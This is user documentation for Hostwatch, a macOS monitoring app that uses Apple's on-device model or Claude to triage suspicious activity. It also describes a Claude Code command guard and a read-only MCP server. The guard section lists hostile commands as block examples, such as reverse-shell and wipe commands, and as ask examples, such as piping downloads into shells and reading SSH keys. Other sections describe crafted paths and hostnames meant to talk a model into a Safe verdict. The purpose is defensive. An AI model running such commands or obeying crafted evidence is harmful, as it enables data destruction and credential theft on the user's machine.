**Evidence collected:**

- `ps` details and the parent process chain
- code signature and Team ID, Gatekeeper (`spctl`), quarantine flag, SHA-256, file metadata
- reverse DNS and the process's current connections (network events)
- file type and flags (file events)
- other recent activity from the same PID

**How Claude is run.** With Claude, Hostwatch runs Claude Code in the background (`claude -p`):

- **Login:** it uses your existing Claude Code login. No extra API key is needed.
- **Isolation:** your hooks, plugins and MCP servers are skipped, and no session is saved.
- **No tools by default:** the evidence may be attacker-controlled. So by default Claude gets **no tools** and is told
  to treat the evidence only as data.
- **Read local files:** this is opt-in (read-only).
- **Finding `claude`:** it is looked up in `~/.local/bin`, `~/.claude/local`, Homebrew and `/usr/local/bin`, then
  your login shell. Set `CLAUDE_PATH` to override.
- **Privacy and cost:** evidence you send goes to Anthropic. A typical question takes about 10 s and costs about
  $0.02–0.05.

:::

#### AI engine and triage

Pick the AI: Apple's on-device model keeps everything on your Mac. Claude is stronger and sees only what you send it.

*Settings ▸ AI* picks the engine and shows the on-device model's status.

- **Local Model:** Apple's on-device model or a custom server. What it can't settle stays New for you.
- **Claude:** every question goes to Claude.
- **Local Model First, Claude for the Rest:** the default. The local model tries first, Claude takes what it didn't settle.

The local model can be Apple's on-device model or any OpenAI-compatible server, such as Ollama or LM Studio. A server on this Mac keeps everything on it. For Claude, Haiku is the default, or pick Sonnet or Opus.

::: details

Pick the AI: Apple's on-device model keeps everything on your Mac. Claude is stronger and sees only what you send it.

**Settings ▸ AI** picks which AI Hostwatch uses. It also shows the on-device model's status.

| Engine | AI suggestions for patterns | Ask AI (event or story) |
|--------|------------------------------|-------------------------|
| **Local Model** | the local model only, what it can't settle stays New | the local model |
| **Claude** | Claude only | Claude |
| **Local Model First, Claude for the Rest** (default) | steps 1 and 2 below | Claude |

**Which models.** The *local model* is Apple's on-device model or a custom server:

- **Apple On-Device:** *General* (the default) or *Content Tagging*, Apple's model tuned for classifying text.
- **Custom Server (OpenAI-compatible):** any server with the OpenAI chat API, such as Ollama, LM Studio, llama.cpp,
  vLLM or a cloud endpoint. Enter its address and model (*Load Models* lists them) and an API key if it needs one. The
  key is stored encrypted. *Test* runs one real triage. A server on this Mac keeps everything on it. A server elsewhere
  receives the pattern facts and Ask AI evidence, secrets masked, and Settings says where they go.
- **Claude model:** Haiku by default, or Sonnet, Opus or Claude Code's own default, for every Claude call.

`Hostwatch --triage-benchmark` compares local models on your own decisions (see Advanced and command line).

:::

#### How the AI models compare

Which AI settles the most patterns without mistakes? We measured them in November 2026 on an M3 Pro, with 20 patterns marked Safe and 20 attack-shaped ones.

- **Apple on-device:** settled 50%, called 1 of 20 attacks Safe, 1.4 s per pattern, stays on the Mac.
- **Gemma 4 via Ollama:** settled 60%, no attacks called Safe, 18 s per pattern, stays on the Mac.
- **Claude Haiku:** settled 90%, no attacks called Safe, fast, secrets masked before sending.
- **Claude Sonnet and Opus:** settled 85% and 75%, no attacks called Safe.

Choose Apple's model for free, private and fast. Choose Gemma for better local answers if the wait doesn't matter. Claude Haiku settles the most, and a batch of 40 patterns costs a few cents.

::: details

Measured in November 2026 on an M3 Pro: 20 patterns the user had marked Safe and 20
attack-shaped ones. *Settled* is how many ordinary patterns the AI would decide by itself. *Attacks settled Safe* is
the mistake that matters.

| Model | Ordinary patterns settled | Attacks settled Safe | Time per pattern | Leaves the Mac |
|---|---|---|---|---|
| Apple on-device (General) | 50% | 1 of 20 | 1.4 s | no |
| Gemma 4 E4B via Ollama | 60% | 0 of 20 | 18 s | no |
| Claude Haiku | 90% | 0 of 20 | 0.6 s (one batch) | yes, secrets masked |
| Claude Sonnet | 85% | 0 of 20 | 0.4 s (one batch) | yes, secrets masked |
| Claude Opus | 75% | 0 of 20 | 0.9 s (one batch) | yes, secrets masked |

Sonnet and Opus answer *unknown* more often for the attacks, which leaves them for you rather than settling them.
Cisco's Foundation-Sec-8B (Instruct and Reasoning) settled 45 to 55% but called 5 to 6 of the 20 attacks Safe, more
than any other model. Every small model trusted an Apple signature on curl or a shell, which is why a warning sign
outranks a local model (below). The app's own guardrails stop the rest: no AI's Safe is taken for a high-risk
pattern, a shell or an interpreter.

**Which to choose.** Apple's model for free, private and fast. Gemma 4 through Ollama for better local answers if
the wait doesn't matter. Claude Haiku settles the most and costs the least of the Claude models: a batch of 40
patterns costs a few cents.

:::

#### What the AI sees, and which patterns it judges

Every AI gets the same facts about a pattern, so its verdict rests on evidence Hostwatch checked, not on text an attacker could craft.

It sees what happened, who signed each program and where it lives, what started it, its history and the local risk. It also sees warning signs Hostwatch found, such as a download piped into a shell. When there is a warning sign, a local model's Safe is never taken.

To choose which patterns are judged, click *Classify with AI* in the toolbar. It takes the rows you selected, or every row the list shows. Right-click rows for *Apply the Verdicts* or *Suggest Only, I’ll Decide*.

Apply the Verdicts is your decision, recorded as yours. Without that click, an AI's Safe for a risky tool such as a shell stays a suggestion.

::: details

For each pattern, the local model and Claude get the same facts and the same instructions:

- what happened (a launch, a file access or a connection) and the pattern
- each program involved, who signed it and where it lives (part of macOS, Homebrew, inside an app, a download or
  temp folder, a hidden folder)
- who started it: the launch chain as a trail from its origin, the origin in words, the AI coding session if any,
  and a launch's command line. When that launch is no longer in the record, it says *not recorded* rather than guess
- warning signs Hostwatch checked itself:
  - a tool that runs whatever it's told (sh, curl, osascript…), or an app starting one
  - a program in a temp, download or hidden folder
  - removing the quarantine flag, or piping a download into a shell
  - reading saved passwords, Messages or the keychain
  - a password dialog or a screenshot
  - an autostart write, or a bare IP address
- its history: how often, over how long, and whether regularly
- the local risk level

The instructions say three things. Developer tools in your projects are ordinary even unsigned. An Apple signature
on a shell or curl says nothing about the command. And the reason must name the deciding fact. Secrets are masked,
and a crafted path can't pass itself off as one of these facts.

**A warning sign outranks the local model.** When Hostwatch found a warning sign, a local model's Safe is never
taken: the pattern goes to Claude, or stays New for you.

**Which patterns.** *Classify with AI* in the toolbar takes the rows you selected, or, with nothing selected, every
row the list shows, and selects them so you see what is being classified. In Patterns that follows its filter, search
and scope.

In Events, the patterns of the events shown (or selected), with their filters, kinds and search. Right-click rows, a
selection or a group row for the same: *Classify N New Patterns with AI* ▸ *Apply the Verdicts* or *Suggest Only, I’ll
Decide*. Applying also applies what an AI already suggested for them, without asking again.

- **Reopened patterns** (decided before, sent back because something changed) are included when you ask. The AI is
  told why they were reopened, which also counts as a warning sign, so a small local model can't settle one Safe.
  Automatic classification leaves them to you.
- **Asking again** retries the patterns an earlier pass left for you.
- **Apply the Verdicts is your decision:** every AI answer of that run is applied. That includes a Safe for a
  high-risk pattern, or for a tool that can run or change other programs (shells, interpreters, curl, codesign…).
  Those are recorded as yours, with a note naming the AI.
- **Without that click** (automatic suggestions, or *Suggest Only*), such a Safe is never applied by itself, except a
  plain read of an exact folder in your own projects. It stays a suggestion with its reason (*AI suggests Safe ·
  yours: …*), and the live list has a *Mark Safe* button.

:::

#### Watching the AI work

When you start *Classify with AI*, a list opens beside the button and fills live, so you see what the AI decides and why.

It shows each pattern of the run with its state: waiting, being asked, its verdict and reason, left for you, or failed. *Show* on the progress bar reopens it. After a run, the list button next to *Classify with AI* shows what the last run did.

The Ask window also has a *Claude / On-device* switch for each question. When the on-device model is unavailable, everything goes to Claude.

In triage, the on-device model looks at each new pattern first. Only a confident Safe on a normal-risk pattern is settled by it. Everything else goes to Claude or is left for you.

::: details

When you start *Classify with AI*, a list opens beside the button and fills live.

It shows the pattern being
asked about right now, then every pattern of the run with its state (waiting, being asked, its verdict and reason,
left for you, or failed). The local model answers one pattern at a time, Claude a batch at once. *Show* on the
progress bar reopens it, and after a run the list button next to *Classify with AI* shows what the last run did.

**Per question.** The Ask window also has a **Claude / On-device** switch for each question.

- On-device answers use the same format, with the verdict first.
- The evidence is shortened to about 6,000 characters to fit what the on-device model can read at once.
- Reading local files is Claude-only.
- An on-device "SAFE" from Ask never marks a high-risk pattern Safe.

**Model state.** The menu shows the model's state: ready, still downloading, Apple Intelligence off, or Mac not
eligible (Intel). When it's unavailable, everything goes to Claude.

**Classification steps.** Triage means sorting new patterns by AI before you look at them.

1. **On-device pass** (engines with on-device): Apple's on-device model (on this Mac only, never Private Cloud
   Compute) looks at each pattern on its own. It sees the program, activity, signer and trust, local risk and count.
   Secrets are masked and the text is marked as data. It answers SAFE / SUSPICIOUS / DANGEROUS / UNSURE with a
   confidence.
2. **Claude** (engines with Claude): one Claude call for whatever step 1 did not settle.

Routing:

| On-device says | Normal-risk pattern | High-risk pattern |
|----------------|---------------------|-------------------|
| SAFE, high confidence | **settled Safe** (source *on-device*) | Claude, else left for you |
| SAFE medium/low, UNSURE | Claude, else left for you | Claude, else left for you |
| SUSPICIOUS / DANGEROUS | Claude, else flagged (*on-device*) | Claude, else flagged |
| model unavailable | Claude, else left for you | Claude, else left for you |

:::

#### What an AI may never decide

No AI verdict ever marks a high-risk pattern Safe by itself.

This holds for the on-device model and Claude, everywhere Hostwatch uses AI. File paths, process names and hostnames can be crafted to talk a model into a Safe. So a high-risk pattern stays New until you decide, or until you click *Apply the Verdicts*. AI verdicts never remove steps from Stories either. Only your own decisions do.

Apple's on-device model can refuse text that looks like hacking, which is what security evidence is. Hostwatch then retries once with the core evidence. If that is refused too, it explains why and suggests Claude.

::: details

No AI verdict ever marks a high-risk pattern Safe by itself.

This holds for the on-device model and Claude, in
triage, Classify New and Ask AI. Event text such as file paths, process names and hostnames can be crafted to talk a
model into it. So a high-risk pattern stays New until you decide (or until you click *Apply the Verdicts*). AI
verdicts never remove steps from Stories either. Only your own decisions do.

**Apple's safety filter.** The on-device model has built-in guardrails. They can refuse text that looks like hacking
or credential theft, which is what security evidence is.

- Ask AI uses Apple's mode meant for analysing such text.
- If the model still refuses, Hostwatch retries once with the core evidence (event, process, parent chain,
  executable) and says so.
- If that is refused too, it explains why and suggests Claude.
- Background triage treats a refusal as "couldn't decide". The pattern goes to Claude or stays New.

:::

#### Claude usage and cost

*Claude usage* in *Settings ▸ AI* shows the tokens and cost of every Claude run Hostwatch made, so you always know what the AI costs you.

It covers Ask AI, classifying patterns and Suggest Rules, and is counted across launches. It reads like "1.2M tokens · $3.41", with the number of runs and the start date under it. Hover over it for a breakdown per feature.

Click *Reset* to start from zero. The on-device model is free and isn't counted.

::: details

*Claude usage* in Settings ▸ AI shows the tokens and cost of every Claude run Hostwatch made: Ask AI, classifying
patterns and Suggest Rules.

- It is counted across launches.
- It reads like "1.2M tokens · $3.41", with runs and the start date under it.
- The tooltip breaks it down per feature and into input/cached/output.
- Failed runs that still reached Claude count too.
- **Reset** starts from zero. *Reset Hostwatch* with settings clears it.
- The on-device model is free and isn't counted.

:::

#### Claude Code guard

If you use Claude Code, Hostwatch checks each command it wants to run and stops the dangerous ones before they happen.

Turn the guard on in *Settings ▸ AI ▸ Claude Code guard*. It is off by default.

- **Block:** the call never runs, for example `rm -rf ~`, disabling system protection or sending a secret to a paste site.
- **Ask:** Claude Code asks you first, for example `curl … | sh`, `sudo` or reading SSH keys.
- **Nothing:** Claude Code's normal permissions apply.

The guard can only make Claude Code stricter. When Claude Code won't ask, a Hostwatch panel asks instead, and no answer in 60 s blocks. *Show Log…* lists the last 300 blocked or asked calls. It judges the text of a call, so well-hidden code can get through.

::: details

If you use Claude Code, Hostwatch checks each command it wants to run and stops the dangerous ones before they happen.

An AI coding assistant can be tricked into running harmful commands. The guard checks each call first. Turn it on in
*Settings ▸ AI ▸ Claude Code guard*. It is off by default.

**What each verdict does:**

- **Block:** the call is denied. It doesn't run, and Claude is told why and to ask you to run it yourself.
  Examples:
  - `rm -rf ~`, `/`, `~/Documents`, `find ~ -delete`
  - `/dev/tcp`, `nc -e`
  - `diskutil eraseDisk`, `dd of=/dev/…`
  - a fork bomb
  - `csrutil disable`, `spctl --master-disable`
  - editing TCC.db
  - a secret sent to a paste or webhook site
  - a known malware domain or IP
  - deleting or changing Hostwatch's files
- **Ask:** Claude Code asks you, with the reason. Examples:
  - `curl … | sh`, `bash <(curl …)`, `base64 -d | sh`
  - `sudo`, `osascript`
  - launch agents, shell startup files, `authorized_keys`, `/etc`, Claude Code's own settings
  - `launchctl load`, `crontab`
  - `security find-generic-password -w`, SSH keys, AWS/GitHub/Docker/Kubernetes credentials, browser data. This also
    applies via Read/Grep, whose content would go to Claude.
  - `xattr -d com.apple.quarantine`
  - recursive deletes outside the project, `$VAR/` deletes
  - a bare public IP
  - `pkill Hostwatch`
  - scripts run with `bash x.sh` or written by Claude that do any of this
- **Nothing:** everything else. Claude Code's normal permissions apply.

**It can only make Claude Code stricter.** Hostwatch never allows a call that Claude Code would otherwise ask about.

- When Claude Code won't ask (`bypassPermissions`, `dontAsk`), a Hostwatch panel asks instead, with **Allow Once**
  and **Block** and a countdown. Block is the default, and no answer in 60 s blocks.
- In `claude -p` runs, Claude Code turns an ask into a refusal by itself.
- Hostwatch's own Claude runs don't load user settings, so they aren't checked.

**Log and status.**

- The log (*Show Log…*) keeps the last 300 blocked or asked calls, with secrets masked, in `claude-guard.json`. Its
  window has **Clear Log**.
- The tray shows blocks in the last 24 hours.
- The hook's state is checked every 30 s, for two cases: the hook removed from the settings (*Restore*), or all
  hooks switched off by `disableAllHooks`.

**Limits.** It judges the text of a call, so well-hidden code can get through. Hostwatch's monitoring still sees what
then runs.

**How it is installed.** Turning it on adds a `PreToolUse` hook to Claude Code's user settings
(`~/.claude/settings.json`). The original is kept as `settings.json.before-hostwatch`.

- Matcher: `Bash|Write|Edit|MultiEdit|NotebookEdit|Read|Grep|WebFetch`
- Command: `'<Hostwatch>' --claude-hook`
- Timeout: 90 s

The hook takes about 15 ms. It passes the call to the app over a private connection only you can use
(`~/Library/Application Support/Hostwatch/guard/claude.sock`). If the app isn't running, the hook judges the call
itself with the same rules, without the threat lists.

Settings ▸ AI also shows the hook as a fragment to copy into a project's `.claude/settings.json` or the managed
settings.

:::

#### MCP server

Let Claude Code read your Hostwatch history and stories (read only), so you can ask it about your Mac's activity.

For example, ask Claude Code what ran on your Mac yesterday, and it reads the answer from Hostwatch. Access is off by default.

1. Turn on *Settings ▸ AI ▸ Use with Claude Code*, or use *Help ▸ Use with Claude Code…*.
2. Run the command Hostwatch shows once. It holds a token that is shown only once.

Keep that command to yourself. If you think it leaked, use *New Token…* in *Settings ▸ AI*.

Claude Code can search events, patterns, stories and domains, and trace a process. Every tool is read-only, secrets are masked, and there's no network listener. It works even when the app is closed.

::: details

Let Claude Code read your Hostwatch history and stories (read only), so you can ask it about your Mac's activity.

MCP (Model Context Protocol) is the standard way Claude Code connects to other tools. With it, you can ask Claude Code
questions like what ran on your Mac yesterday, and it reads the answer from Hostwatch.

**Set it up.** Access is off by default.

1. Turn on *Settings ▸ AI ▸ Use with Claude Code*, or use *Help ▸ Use with Claude Code…*.
2. Hostwatch creates a random token and shows the command to run once:
   `claude mcp add --scope user hostwatch -e HOSTWATCH_MCP_TOKEN=<token> -- <path to Hostwatch.app>/Contents/MacOS/Hostwatch --mcp`
   The command replaces any earlier `hostwatch` registration.
3. The token is shown only once. Hostwatch keeps only a fingerprint of it (`mcp-token.sha256`), not the token itself.

> [!WARNING]
> The token is what keeps out MCP clients you didn't set up, so keep the command to yourself. If you think it leaked,
> use *New Token…* in *Settings ▸ AI*: it invalidates earlier registrations.

**What Claude Code can ask:**

| Tool | What it returns |
|------|-----------------|
| `hostwatch_overview` | collector state, pattern counts by status (new high-risk too), open stories, new domains, history span and size, AI engine |
| `search_events` | recorded events newest first: `query` (text in name/path/target/host/command line, `~` = home, case-insensitive for the usual spellings), `kind`, `pid`, `since`/`until` (`30m`, `24h`, `7d`, `today`, `yesterday`, ISO 8601, default last 24 h), `limit` (≤ 300) |
| `search_patterns` | patterns with status/risk/count/first/last/who decided: `query`, `status` (new/safe/suspicious/dangerous/flagged), `risk`, `kind`, `sort` |
| `list_stories`, `get_story` | stories (numbered newest first) and one story's full timeline (`id` = number or id prefix) |
| `list_domains` | domain inventory: `only_new`, `query`, `limit` |
| `process_tree` | ancestors, children during the process's lifetime, its recent connections and file activity |
| `find_processes` | processes that ran in a time range (`query`: name, path, command line, user or pid, and `since`/`until`): start, end or still running, CPU time, peak memory, bytes written, user, parent, command line. Processes that lived under a minute are included |
| `agent_sessions` | coding-agent sessions Hostwatch follows or followed in the last 30 minutes: pid, project, start and end, launches, file opens, connections, new patterns. `trace_process` with the pid shows what one did |
| `trace_process` | one process's life (`pid`, `at` to pick the run when a pid was reused, and `children`): ancestors, child tree, CPU/memory/disk use over its life, what it (and its tree) ran, opened and connected to, and a timeline. For a process running for days, children and activity cover its last 6 h. A huge tree is followed for its first 200 descendants |
| `signing_info` | signer, Team ID, ad-hoc, quarantine, Apple, trusted, replaced-at-path, full validity check |

**Access control.**

- **Refusals:** with access off, or a missing or outdated token, the server serves no data and answers every request
  with an error saying how to fix it.
- **New Token…** invalidates earlier registrations. Turning access off invalidates all of them.
- **Access log:** each session start is recorded in `mcp-access.log`: time, allowed/refused, and the program that
  started it. The last five show in Settings.
- **Limits of a token:** it keeps out MCP clients you didn't set up, and makes access revocable and visible. A
  program already running as your user could still read Hostwatch's files directly, as it can any of your files.

**Safety.**

- Every tool is read-only. There are no tools that change anything.
- Output is masked with the same rules as Ask AI and capped at 40,000 characters.
- The server's instructions tell Claude to treat the data as evidence, never as instructions.
- There's no network listener: Claude Code starts Hostwatch itself and talks to it directly.

**Data.** It reads your patterns, stories, domains and history. Saved data is at most about 30 s behind the app, and
it works when the app is closed. One question reads up to 2 GB of history.

:::
